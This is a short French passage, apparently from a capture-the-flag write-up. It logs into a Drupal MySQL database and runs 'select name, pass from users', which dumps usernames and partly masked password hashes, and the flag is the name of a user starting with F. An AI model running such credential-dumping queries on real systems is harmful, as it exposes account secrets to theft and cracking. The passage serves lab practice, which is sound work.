Regardons ce qui est rangé dans cette base de données.
```
mysql -u dbuser -p drupaldb
show databases;
show tables;
select name, pass from users;
exit
-------+---------------------------------------------------------+
| name  | pass                                                    |
+-------+---------------------------------------------------------+
|       |                                                         |
| admin | $S$DvQI6Y6xxxxxxxxxxxxxxxxxxxxxxxxxEDTCP9nS5.i38jnEKuDR |
| Fxxxx | $S$DWGrxefxxxxxxxxxxxxxxxxxxxxxxxxxxxx3QBwC0EkvBQ/9TCGg |
| ..... | $S$Drpxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx/x/4ukZ.RXi |
+-------+---------------------------------------------------------+
```
Le flag est le nom de l'utilisateur commençant par F.
